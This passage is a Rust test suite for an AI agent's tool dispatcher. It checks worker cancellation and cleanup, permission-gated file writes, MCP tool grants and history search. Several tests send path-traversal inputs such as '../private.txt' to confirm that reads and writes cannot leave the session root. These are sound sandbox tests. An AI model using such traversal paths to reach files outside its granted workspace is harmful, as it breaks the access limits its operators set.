        let mut client = BufReader::new(client);
        let mut list = String::new();
        tokio::time::timeout(Duration::from_secs(5), client.read_line(&mut list))
            .await
            .unwrap()
            .unwrap();
        let tools: Value = serde_json::from_str(&list).unwrap();
        assert!(
            tools["result"]
                .as_array()
                .unwrap()
                .iter()
                .any(|spec| spec["name"] == "runtime_exec")
        );
        let mut client = client.into_inner();
        let request = json!({"name": "runtime_exec", "arguments": {"code":
            "import os, time, subprocess, sys\nfrom pathlib import Path\nsubprocess.Popen([sys.executable, '-c', \"import os, signal, time; from pathlib import Path; signal.signal(signal.SIGTERM, signal.SIG_IGN); Path('child.pid').write_text(str(os.getpid())); time.sleep(60)\"])\nborg.exec(\"/bin/sh -c 'echo $$ > managed.pid; exec sleep 60'\", yield_time_ms=1)\nPath('worker.pid').write_text(str(os.getpid()))\ntime.sleep(60)\nPath('late-write').write_text('must not run')"
        }});
        client
            .write_all(format!("{request}\n").as_bytes())
            .await
            .unwrap();
        let (pid, child_pid, managed_pid): (i32, i32, i32) =
            tokio::time::timeout(Duration::from_secs(5), async {
                loop {
                    if let Ok(pid) =
                        tokio::fs::read_to_string(directory.path().join("worker.pid")).await
                        && let Ok(pid) = pid.parse()
                        && let Ok(child_pid) =
                            tokio::fs::read_to_string(directory.path().join("child.pid")).await
                        && let Ok(child_pid) = child_pid.parse()
                        && let Ok(managed_pid) =
                            tokio::fs::read_to_string(directory.path().join("managed.pid")).await
                        && let Ok(managed_pid) = managed_pid.trim().parse()
                    {
                        break (pid, child_pid, managed_pid);
                    }
                    tokio::time::sleep(Duration::from_millis(10)).await;
                }
            })
            .await
            .expect("runtime must start before cancellation");
        let mut child_cleanup = ChildCleanup(child_pid);
        if server_shutdown {
            shutdown.cancel();
        } else {
            drop(client);
        }
        tokio::time::timeout(Duration::from_secs(3), task)
            .await
            .expect("connection must finish cancellation cleanup")
            .unwrap();
        assert_eq!(
            unsafe { libc::kill(pid, 0) },
            -1,
            "cancelled worker must be reaped"
        );
        tokio::time::timeout(Duration::from_secs(2), async {
            loop {
                let status = tokio::process::Command::new("ps")
                    .args(["-o", "stat=", "-p", &child_pid.to_string()])
                    .output()
                    .await
                    .unwrap();
                let status = String::from_utf8_lossy(&status.stdout);
                // Orphan zombies cannot run and are reaped by the OS, not by Borg.
                if status.trim().is_empty() || status.trim().starts_with('Z') {
                    break;
                }
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
        })
        .await
        .expect("a child ignoring SIGTERM must still be stopped");
        child_cleanup.0 = 0;
        tokio::time::timeout(Duration::from_secs(3), async {
            while unsafe { libc::kill(managed_pid, 0) } == 0 {
                tokio::time::sleep(Duration::from_millis(10)).await;
            }
        })
        .await
        .expect("commands launched through Borg must also be reaped");
        assert!(!directory.path().join("late-write").exists());
        let next = dispatcher
            .call("runtime_exec", json!({"code": "40 + 2"}))
            .await
            .unwrap();
        assert_eq!(next["value"], 42, "next call must get a usable worker");
    }
}

// The advisory sends the model to reconcile effects through query_history.
// After a plain exception in code that made no host call it only buries the
// real error.
#[tokio::test]
async fn runtime_errors_carry_the_host_call_advisory_only_after_host_calls() {
    let directory = tempdir().unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Claude,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let plain = dispatcher
        .call("runtime_exec", json!({"code": "raise ValueError('plain')"}))
        .await
        .unwrap_err();
    let plain = format!("{plain:#}");
    assert!(
        plain.contains("ValueError: plain") && !plain.contains("host call"),
        "{plain}"
    );
    let dispatched = dispatcher
        .call(
            "runtime_exec",
            json!({"code": "borg.list('.')\nraise ValueError('after a call')"}),
        )
        .await
        .unwrap_err();
    let dispatched = format!("{dispatched:#}");
    assert!(
        dispatched.contains("dispatched 1 host call(s)"),
        "{dispatched}"
    );
}

#[tokio::test]
async fn workspace_mutations_preserve_authorization_and_file_contents_on_failure() {
    let directory = tempdir().unwrap();
    let root = directory.path().join("workspace");
    std::fs::create_dir(&root).unwrap();
    let session_id = Uuid::new_v4();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(&root),
        CodingProvider::Codex,
        session_id,
        false,
        None,
        None,
        root.clone(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::Manual,
    )
    .with_resource_limits(Some(HostResourceLimits {
        max_file_transfer_bytes: 16,
        ..HostResourceLimits::default()
    }));
    let mut host = DispatcherRuntimeHost {
        parent_tool_call_id: "test-runtime-call".to_string(),
        session_id,
        root: root.clone(),
        allow_effects: false,
        dispatcher: dispatcher.clone(),
        host_calls: Arc::new(AtomicUsize::new(0)),
        staged_attachments: Arc::new(std::sync::Mutex::new(Vec::new())),
        input_woke_wait: Arc::new(std::sync::atomic::AtomicBool::new(false)),
        session_store: None,
        runtime_worker_id: Uuid::new_v4(),
        process_cancellation: CancellationToken::new(),
    };
    let create = serde_json::json!({"path": "sample.txt", "content": "same same"});
    assert!(host.call("write_file", create.clone()).await.is_err());
    assert!(!root.join("sample.txt").exists());
    // Sharing the implementation must not expose an unguarded MCP mutation route.
    assert!(dispatcher.call("write_file", create.clone()).await.is_err());
    assert!(
        dispatcher
            .specs()
            .iter()
            .all(|spec| !matches!(spec["name"].as_str(), Some("write_file" | "edit_file")))
    );

    host.allow_effects = true;
    host.call("write_file", create.clone()).await.unwrap();
    assert!(host.call("write_file", create).await.is_err());
    let edit = serde_json::json!({"path": "sample.txt", "old_text": "same", "new_text": "new"});
    assert!(host.call("edit_file", edit.clone()).await.is_err());
    assert_eq!(
        std::fs::read_to_string(root.join("sample.txt")).unwrap(),
        "same same"
    );
    let mut replace_all = edit;
    replace_all["replace_all"] = serde_json::json!(true);
    host.call("edit_file", replace_all).await.unwrap();
    assert_eq!(
        std::fs::read_to_string(root.join("sample.txt")).unwrap(),
        "new new"
    );

    for arguments in [
        serde_json::json!({"path": "sample.txt", "content": "x".repeat(17), "overwrite": true}),
        serde_json::json!({"path": "../outside.txt", "content": "outside"}),
    ] {
        assert!(host.call("write_file", arguments).await.is_err());
    }
    assert!(
        host.call(
            "edit_file",
            serde_json::json!({
                "path": "sample.txt", "old_text": "new new", "new_text": "x".repeat(17),
            })
        )
        .await
        .is_err()
    );
    assert_eq!(
        std::fs::read_to_string(root.join("sample.txt")).unwrap(),
        "new new"
    );
    assert!(!directory.path().join("outside.txt").exists());
    host.allow_effects = false;
    assert!(
        host.call(
            "edit_file",
            serde_json::json!({
                "path": "sample.txt", "old_text": "new new", "new_text": "denied",
            })
        )
        .await
        .is_err()
    );
    assert_eq!(
        std::fs::read_to_string(root.join("sample.txt")).unwrap(),
        "new new"
    );
}

#[tokio::test]
async fn mcp_workspace_reads_are_bounded_and_cannot_escape_the_session_root() {
    let directory = tempdir().unwrap();
    let root = directory.path().join("workspace");
    std::fs::create_dir(&root).unwrap();
    std::fs::write(root.join("sample.txt"), "first\nneedle\nlast\n").unwrap();
    std::fs::write(directory.path().join("private.txt"), "private needle").unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(&root),
        CodingProvider::Claude,
        Uuid::new_v4(),
        false,
        None,
        None,
        root,
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::Manual,
    );
    let (client, server) = tokio::io::duplex(8192);
    let task = tokio::spawn(serve_agent_tool_connection(
        server,
        dispatcher,
        None,
        CancellationToken::new(),
    ));
    let (read, mut write) = tokio::io::split(client);
    let mut lines = BufReader::new(read).lines();
    for (name, arguments, denied) in [
        ("__borg_tools", json!({}), false),
        (
            "read_file",
            json!({"action":"read", "path":"sample.txt", "offset_line":2, "limit_lines":1}),
            false,
        ),
        (
            "search_files",
            json!({"action":"search", "pattern":"needle", "path":"."}),
            false,
        ),
        ("list_files", json!({"action":"list", "path":"."}), false),
        (
            "read_file",
            json!({"action":"read", "path":"../private.txt"}),
            true,
        ),
        (
            "search_files",
            json!({"action":"search", "pattern":"needle", "path":".."}),
            true,
        ),
        ("list_files", json!({"action":"list", "path":".."}), true),
    ] {
        let request = json!({"name":name, "arguments":arguments}).to_string() + "\n";
        write.write_all(request.as_bytes()).await.unwrap();
        let line = tokio::time::timeout(Duration::from_secs(5), lines.next_line())
            .await
            .unwrap()
            .unwrap()
            .unwrap();
        let response: Value = serde_json::from_str(&line).unwrap();
        assert_eq!(
            response.get("error").is_some(),
            denied,
            "{name}: {response}"
        );
        if denied {
            continue;
        }
        let result = &response["result"];
        match name {
            "__borg_tools" => {
                for name in ["read_file", "search_files", "list_files"] {
                    assert!(
                        result
                            .as_array()
                            .unwrap()
                            .iter()
                            .any(|spec| spec["name"] == name)
                    );
                }
            }
            "read_file" => {
                assert_eq!(result["text"], "needle\n");
                assert_eq!(result["next_line"], 3);
            }
            "search_files" => {
                assert_eq!(result["matches"].as_array().unwrap().len(), 1);
                assert_eq!(result["matches"][0]["line"], 2);
            }
            "list_files" => assert_eq!(result["entries"][0]["name"], "sample.txt"),
            _ => unreachable!(),
        }
    }
    drop(write);
    drop(lines);
    task.await.unwrap();
}

#[test]
fn borg_executable_uses_existing_current_binary() {
    let directory = tempdir().unwrap();
    let executable = directory.path().join("borg");
    std::fs::write(&executable, b"borg").unwrap();

    assert_eq!(resolve_borg_executable(&executable).unwrap(), executable);
}

#[cfg(target_os = "linux")]
#[test]
fn borg_executable_recovers_path_after_atomic_upgrade() {
    let directory = tempdir().unwrap();
    let executable = directory.path().join("borg");
    std::fs::write(&executable, b"replacement").unwrap();
    let deleted_identity = PathBuf::from(format!("{} (deleted)", executable.display()));

    assert_eq!(
        resolve_borg_executable(&deleted_identity).unwrap(),
        executable
    );
}

#[derive(Clone, Default)]
struct RecordingPeerExecutor {
    prompts: Arc<StdMutex<Vec<String>>>,
}

#[async_trait::async_trait]
impl crate::AgentTurnExecutor for RecordingPeerExecutor {
    async fn speed_support(
        &self,
        provider: CodingProvider,
        _model: &str,
        _provider_context: Option<&crate::RuntimeProviderContext>,
    ) -> Result<crate::SpeedSupport> {
        Ok(crate::SpeedSupport {
            fast: provider.supports_fast(),
            ultrafast: provider == CodingProvider::Codex,
        })
    }

    async fn execute(
        &self,
        turn: crate::AgentTurn,
        events: mpsc::Sender<SessionEventKind>,
        _controls: Option<mpsc::Receiver<crate::AgentTurnControl>>,
    ) -> Result<crate::AgentTurnResult> {
        let response = {
            let mut prompts = self.prompts.lock().expect("peer prompt lock");
            let response = format!("persistent peer reply {}", prompts.len() + 1);
            prompts.push(turn.prompt);
            response
        };
        events
            .send(SessionEventKind::Message {
                message_id: Uuid::new_v4(),
                actor: EventActor::Assistant,
                text: "I am checking the supplied evidence before deciding.".to_string(),
                attachments: Vec::new(),
                status: MessageStatus::Complete,
                delivery: None,
            })
            .await
            .map_err(|_| anyhow::anyhow!("peer event receiver closed"))?;
        Ok(crate::AgentTurnResult {
            provider_session_id: Some("persistent-peer-session".to_string()),
            final_text: response,
        })
    }
}

#[derive(Clone)]
struct ControlledPeerExecutor {
    calls: Arc<AtomicUsize>,
    first_started: Arc<tokio::sync::Notify>,
    release_first: Arc<tokio::sync::Notify>,
}

#[async_trait::async_trait]
impl crate::AgentTurnExecutor for ControlledPeerExecutor {
    async fn execute(
        &self,
        turn: crate::AgentTurn,
        events: mpsc::Sender<SessionEventKind>,
        _controls: Option<mpsc::Receiver<crate::AgentTurnControl>>,
    ) -> Result<crate::AgentTurnResult> {
        let call = self.calls.fetch_add(1, Ordering::SeqCst) + 1;
        events
            .send(SessionEventKind::Message {
                message_id: Uuid::new_v4(),
                actor: EventActor::Assistant,
                text: format!("peer progress {call}: {}", turn.prompt.len()),
                attachments: Vec::new(),
                status: MessageStatus::Complete,
                delivery: None,
            })
            .await
            .map_err(|_| anyhow::anyhow!("peer event receiver closed"))?;
        if call == 1 {
            self.first_started.notify_waiters();
            self.release_first.notified().await;
        }
        Ok(crate::AgentTurnResult {
            provider_session_id: Some("controlled-peer-session".to_string()),
            final_text: format!("peer final {call}"),
        })
    }
}

#[derive(Clone, Default)]
struct EmptyPeerExecutor;

#[async_trait::async_trait]
impl crate::AgentTurnExecutor for EmptyPeerExecutor {
    async fn execute(
        &self,
        _turn: crate::AgentTurn,
        _events: mpsc::Sender<SessionEventKind>,
        _controls: Option<mpsc::Receiver<crate::AgentTurnControl>>,
    ) -> Result<crate::AgentTurnResult> {
        Ok(crate::AgentTurnResult {
            provider_session_id: Some("empty-peer-session".to_string()),
            final_text: String::new(),
        })
    }
}

fn test_provider_capabilities() -> Vec<crate::ProviderCapability> {
    [
        CodingProvider::Codex,
        CodingProvider::Claude,
        CodingProvider::OpenRouter,
        CodingProvider::OpenAiCompatible,
    ]
    .into_iter()
    .map(|provider| crate::ProviderCapability {
        provider,
        installed: true,
        version: Some("test".to_string()),
        authenticated: true,
        auth_detail: Some("test credentials".to_string()),
        auth_methods: vec![crate::ProviderAuthMethod::Subscription],
        can_spawn: true,
        usage: None,
        billing: None,
        accounts: Vec::new(),
        account_strategy: None,
    })
    .collect()
}

fn launch() -> LaunchSession {
    LaunchSession {
        request_id: Uuid::new_v4(),
        cwd: PathBuf::from("/workspace"),
        provider: CodingProvider::Codex,
        model: Some("gpt-test".into()),
        effort: Some("high".into()),
        fast: Some(false),
        ultrafast: None,
        response_language: crate::ResponseLanguage::Auto,
        permission_mode: PermissionMode::Manual,
        name: None,
        initial_prompt: None,
        capabilities: crate::SessionCapabilities {
            provider_capabilities: test_provider_capabilities(),
            ..crate::SessionCapabilities::default()
        },
        subagent_concurrency_limit: None,
        extension_skill_roots: Vec::new(),
        team_policy: None,
    }
}

#[tokio::test]
async fn persistent_runtime_supports_a_surf_calibration_notebook() {
    let command = std::env::var("BORG_PYTHON_RUNTIME").unwrap_or_else(|_| {
        if cfg!(windows) {
            "python".to_string()
        } else {
            "python3".to_string()
        }
    });
    if !tokio::process::Command::new(command)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let directory = tempdir().unwrap();
    std::fs::write(
        directory.path().join("reference.jsonl"),
        "{\"tick\":0,\"position\":[0.0,0.0],\"speed\":100.0}\n{\"tick\":1,\"position\":[1.0,0.0],\"speed\":101.0}\n",
    )
    .unwrap();
    let session_id = Uuid::new_v4();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        session_id,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );

    dispatcher
        .call(
            "runtime_exec",
            serde_json::json!({
                "code": "import json\nreference = [json.loads(line) for line in borg.read('reference.jsonl')['text'].splitlines()]\ndef compare(candidate):\n    errors = [((row['position'][0] - ref['position'][0]) ** 2 + (row['position'][1] - ref['position'][1]) ** 2) ** 0.5 for row, ref in zip(candidate, reference)]\n    return {'ticks': len(errors), 'position_rmse': (sum(error * error for error in errors) / len(errors)) ** 0.5, 'position_max': max(errors), 'first_divergence': next((index for index, error in enumerate(errors) if error > 0.001), None)}"
            }),
        )
        .await
        .unwrap();
    let metrics = dispatcher
        .call(
            "runtime_exec",
            serde_json::json!({
                "code": "candidate = [{'position': [0.0, 0.0]}, {'position': [1.25, 0.0]}]\ncompare(candidate)"
            }),
        )
        .await
        .unwrap();

    assert_eq!(metrics["persistent"], true);
    assert_eq!(metrics["value"]["ticks"], 2);
    assert_eq!(metrics["value"]["first_divergence"], 1);
    assert!(metrics["value"]["position_max"].as_f64().unwrap() > 0.24);
}

#[tokio::test]
async fn dispatcher_can_select_the_optional_bun_javascript_runtime() {
    let command = std::env::var("BORG_BUN_RUNTIME").unwrap_or_else(|_| "bun".to_string());
    if !tokio::process::Command::new(command)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let directory = tempdir().unwrap();
    let session_id = Uuid::new_v4();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        session_id,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let result = dispatcher
        .call(
            "runtime_exec",
            json!({
                "runtime": "javascript",
                "code": "answer = 40\nanswer = answer + 2\nanswer"
            }),
        )
        .await
        .unwrap();
    assert_eq!(result["runtime"], "javascript");
    assert_eq!(result["value"], 42);
}

#[tokio::test]
async fn dispatcher_and_python_share_the_canonical_lossless_history_query() {
    let command = std::env::var("BORG_PYTHON_RUNTIME").unwrap_or_else(|_| {
        if cfg!(windows) {
            "python".to_string()
        } else {
            "python3".to_string()
        }
    });
    if !tokio::process::Command::new(command)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let directory = tempdir().unwrap();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let session_id = Uuid::new_v4();
    store.create_session(session_id).await.unwrap();
    store
        .append(SessionEvent::new(
            session_id,
            0,
            SessionEventKind::Message {
                message_id: Uuid::new_v4(),
                actor: EventActor::User,
                text: "durable alpha evidence".to_string(),
                attachments: Vec::new(),
                status: MessageStatus::Complete,
                delivery: None,
            },
        ))
        .await
        .unwrap();
    let autonomy: Option<std::sync::Arc<dyn crate::autonomy::AutonomyStore>> =
        store.autonomy_store().await.unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        session_id,
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        autonomy,
        Some(std::sync::Arc::new(store.clone()) as std::sync::Arc<dyn crate::SessionStore>),
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );

    let direct = dispatcher
        .call("query_history", json!({ "text": "alpha evidence" }))
        .await
        .unwrap();
    assert_eq!(direct["backend"], "postgres_tsvector");
    assert_eq!(direct["hits"].as_array().unwrap().len(), 1);

    let direct_index = dispatcher
        .call("history_index", json!({ "after_sequence": 0, "limit": 10 }))
        .await
        .unwrap();
    assert_eq!(direct_index["documents"].as_array().unwrap().len(), 1);
    assert_eq!(direct_index["next_after_sequence"], 1);
    assert_eq!(direct_index["page_truncated"], false);
    assert!(direct_index["page_bytes"].as_u64().unwrap() > 0);

    let through_python = dispatcher
        .call(
            "runtime_exec",
            json!({ "code": "borg.history('alpha evidence')['hits'][0]['event']['sequence']" }),
        )
        .await
        .unwrap();
    assert_eq!(through_python["value"], 1);

    let through_history_index = dispatcher
        .call(
            "runtime_exec",
            json!({
                "code": "page = borg.history_index(0, 10)\npage['documents'][0]['content']"
            }),
        )
        .await
        .unwrap();
    assert!(
        through_history_index["value"]
            .as_str()
            .is_some_and(|content| content.contains("alpha evidence"))
    );
    scratch.discard().await;
}

#[tokio::test]
async fn history_index_reports_oversized_documents_without_exceeding_runtime_budget() {
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let session_id = Uuid::new_v4();
    store.create_session(session_id).await.unwrap();
    let event = SessionEvent::new(
        session_id,
        0,
        SessionEventKind::Message {
            message_id: Uuid::new_v4(),
            actor: EventActor::User,
            text: "x".repeat(800_000),
            attachments: Vec::new(),
            status: MessageStatus::Complete,
            delivery: None,
        },
    );
    let event_id = event.id;
    store.append(event).await.unwrap();

    let page = history_index_response(
        &store,
        session_id,
        HistoryIndexArgs {
            after_sequence: Some(0),
            limit: Some(10),
        },
    )
    .await
    .unwrap();

    assert!(page["documents"].as_array().unwrap().is_empty());
    assert_eq!(page["next_after_sequence"], 0);
    assert_eq!(page["has_more"], true);
    assert_eq!(page["page_truncated"], true);
    assert!(page["page_bytes"].as_u64().unwrap() < 768 * 1024);
    assert_eq!(page["oversized_document"]["event_id"], event_id.to_string());
    assert!(
        page["oversized_document"]["content_bytes"]
            .as_u64()
            .is_some_and(|bytes| bytes > 768 * 1024)
    );
    scratch.discard().await;
}

#[tokio::test]
async fn persistent_runtime_can_call_only_the_granted_external_mcp_tools() {
    let command = std::env::var("BORG_PYTHON_RUNTIME").unwrap_or_else(|_| {
        if cfg!(windows) {
            "python".to_string()
        } else {
            "python3".to_string()
        }
    });
    if !tokio::process::Command::new(&command)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let directory = tempdir().unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    let script = r#"
read _initialize
printf '%s\n' '{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2024-11-05","capabilities":{},"serverInfo":{"name":"fake","version":"1"}}}'
read _initialized
read _list
printf '%s\n' '{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"lookup","description":"Lookup","inputSchema":{"type":"object"}},{"name":"private","description":"Not granted","inputSchema":{"type":"object"}}]}}'
read _call
printf '%s\n' '{"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"retrieved"}]}}'
read _call
printf '%s\n' '{"jsonrpc":"2.0","id":4,"result":{"content":[{"type":"text","text":"retrieved"}]}}'
read _call
printf '%s\n' '{"jsonrpc":"2.0","id":5,"result":{"content":[{"type":"text","text":"generic"}]}}'
read _call
printf '%s\n' '{"jsonrpc":"2.0","id":6,"result":{"content":[{"type":"text","text":"direct"}]}}'
read _call
printf '%s\n' '{"jsonrpc":"2.0","id":7,"result":{"content":[{"type":"text","text":"public-direct"}]}}'
read _call
printf '%s\n' '{"jsonrpc":"2.0","id":8,"result":{"content":[{"type":"text","text":"public-named"}]}}'
"#;
    dispatcher
        .configure_runtime_mcp(vec![borg_provider::mcp::ExternalMcpServer {
            name: "retrieval".to_string(),
            command: "sh".to_string(),
            args: vec!["-c".to_string(), script.to_string()],
            env: BTreeMap::new(),
            allowed_tools: vec!["lookup".to_string()],
        }])
        .await
        .unwrap();

    let result = dispatcher
        .call(
            "runtime_exec",
            json!({
                "code": "tools = borg.mcp_tools()\nresponse = borg.mcp('mcp__retrieval__lookup', {'query': 'alpha'})\n{'tool': tools[0]['name'], 'text': response['content'][0]['text']}"
            }),
        )
        .await
        .unwrap();
    assert_eq!(
        result["value"],
        json!({"tool": "mcp__retrieval__lookup", "text": "retrieved"})
    );

    dispatcher
        .call(
            "create_retrieval_adapter",
            json!({
                "id": "mcp-ranker",
                "description": "Use the granted product search boundary",
                "source": "def retrieve(query):\n    response = borg.mcp('mcp__retrieval__lookup', {'query': query})\n    return {'query': query, 'text': response['content'][0]['text']}\n"
            }),
        )
        .await
        .unwrap();
    let adapter_result = dispatcher
        .call(
            "runtime_exec",
            json!({
                "code": "borg.retrieval_adapter('mcp-ranker', 'beta')"
            }),
        )
        .await
        .unwrap();
    assert_eq!(
        adapter_result["value"],
        json!({"query": "beta", "text": "retrieved"})
    );
    // Generic tool and direct-call names must use the same granted MCP
    // runtime, rather than falling through to the subagent dispatcher.
    let generic = tokio::time::timeout(Duration::from_secs(5), dispatcher.call("runtime_exec", json!({"code":
        "names = {tool['name'] for tool in borg.tools()}\nassert 'mcp__retrieval__lookup' in names and 'mcp__retrieval__private' not in names, names\nnamed = borg.mcp__retrieval__lookup(query='gamma', action='lookup')\ndirect = borg.call('mcp__retrieval__lookup', {'query': 'delta', 'action': 'lookup'})\n[named['content'][0]['text'], direct['content'][0]['text']]"
    }))).await.unwrap().unwrap();
    assert_eq!(generic["value"], json!(["generic", "direct"]));
    let denied = dispatcher
        .call(
            "runtime_exec",
            json!({"code":
                "borg.call('mcp__retrieval__private', {})"
            }),
        )
        .await
        .unwrap_err();
    assert!(!denied.to_string().is_empty());
    #[cfg(unix)]
    {
        let _server = AgentToolServer::start(
            directory.path(),
            dispatcher.actor_session_id,
            dispatcher.clone(),
        )
        .await
        .unwrap();
        let mut environment = _server.external_mcp_server().unwrap().env;
        crate::command_clients::install(directory.path(), &mut environment).unwrap();
        dispatcher.configure_command_environment(environment);
        std::fs::write(directory.path().join("sdk_mcp.py"), r#"import borg
names = {tool['name'] for tool in borg.tools()}
assert 'mcp__retrieval__lookup' in names and 'mcp__retrieval__private' not in names, names
assert borg.call('mcp__retrieval__lookup', query='sdk', action='lookup')['content'][0]['text'] == 'public-direct'
assert borg.mcp__retrieval__lookup(query='sdk')['content'][0]['text'] == 'public-named'
print('sdk-mcp-ok', flush=True)
"#).unwrap();
        let sdk = tokio::time::timeout(
            Duration::from_secs(8),
            dispatcher.call(
                "exec",
                json!({
                    "cmd": format!("{} sdk_mcp.py", serde_json::to_string(&command).unwrap()),
                    "yield_time_ms": 5000, "timeout_ms": 6000,
                }),
            ),
        )
        .await
        .unwrap()
        .unwrap();
        assert_eq!(sdk["exit_code"], 0, "{sdk}");
        assert_eq!(sdk["stdout"].as_str().unwrap().trim(), "sdk-mcp-ok");
    }
    dispatcher
        .persistent_runtimes
        .stop_session(dispatcher.actor_session_id)
        .await;
}

#[tokio::test]
async fn extension_mcp_grant_is_available_through_the_persistent_environment_binding() {
    let command = std::env::var("BORG_PYTHON_RUNTIME").unwrap_or_else(|_| {
        if cfg!(windows) {
            "python".to_string()
        } else {
            "python3".to_string()
        }
    });
    if !tokio::process::Command::new(&command)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let directory = tempdir().unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    dispatcher.configure_runtime_mcp(Vec::new()).await.unwrap();
    let script = r#"
read _initialize
printf '%s\n' '{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2024-11-05","capabilities":{},"serverInfo":{"name":"surf","version":"1"}}}'
read _initialized
read _list
printf '%s\n' '{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"map.generate","description":"Generate a map","inputSchema":{"type":"object"}}]}}'
read _call
printf '%s\n' '{"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"tick advanced"}]}}'
"#;
    dispatcher
        .configure_runtime_mcp_extensions(vec![borg_provider::mcp::ExternalMcpServer {
            name: "surf-lab__lab".to_string(),
            command: "sh".to_string(),
            args: vec!["-c".to_string(), script.to_string()],
            env: BTreeMap::new(),
            allowed_tools: vec!["map.generate".to_string()],
        }])
        .await
        .unwrap();

    let result = dispatcher
        .call(
            "runtime_exec",
            json!({
                "code": "env = borg.environment('surf-lab', 'lab')\ntools = env.tools()\nresponse = env.call('map.generate', {'seed': 7})\n{'tool': tools[0]['name'], 'text': response['content'][0]['text']}"
            }),
        )
        .await
        .unwrap();
    assert_eq!(
        result["value"],
        json!({"tool": "mcp__surf_lab__lab__map_generate", "text": "tick advanced"})
    );
}

#[tokio::test]
async fn read_only_runtime_allows_scoped_semantic_search_only() {
    let command = std::env::var("BORG_PYTHON_RUNTIME").unwrap_or_else(|_| {
        if cfg!(windows) {
            "python".to_string()
        } else {
            "python3".to_string()
        }
    });
    if !tokio::process::Command::new(&command)
        .arg("--version")
        .output()
        .await
        .is_ok_and(|output| output.status.success())
    {
        return;
    }
    let directory = tempdir().unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::Manual,
    );
    let script = r#"
read _initialize
printf '%s\n' '{"jsonrpc":"2.0","id":1,"result":{"protocolVersion":"2024-11-05","capabilities":{},"serverInfo":{"name":"fake","version":"1"}}}'
read _initialized
read _list
printf '%s\n' '{"jsonrpc":"2.0","id":2,"result":{"tools":[{"name":"search_documents","description":"Search","inputSchema":{"type":"object"}}]}}'
read _call
printf '%s\n' '{"jsonrpc":"2.0","id":3,"result":{"content":[{"type":"text","text":"semantic hit"}]}}'
"#;
    dispatcher
        .configure_runtime_mcp(vec![borg_provider::mcp::ExternalMcpServer {
            name: "borg".to_string(),
            command: "sh".to_string(),
            args: vec!["-c".to_string(), script.to_string()],
            env: BTreeMap::new(),
            allowed_tools: vec!["search_documents".to_string()],
        }])
        .await
        .unwrap();

    let runtime = PersistentRuntimeRegistry::default()
        .python_for_session(Uuid::new_v4(), directory.path(), None)
        .await;
    let host: Arc<dyn RuntimeHost> = Arc::new(DispatcherRuntimeHost {
        parent_tool_call_id: "test-runtime-call".to_string(),
        session_id: Uuid::new_v4(),
        root: directory.path().to_path_buf(),
        allow_effects: false,
        dispatcher: dispatcher.clone(),
        host_calls: Arc::new(AtomicUsize::new(0)),
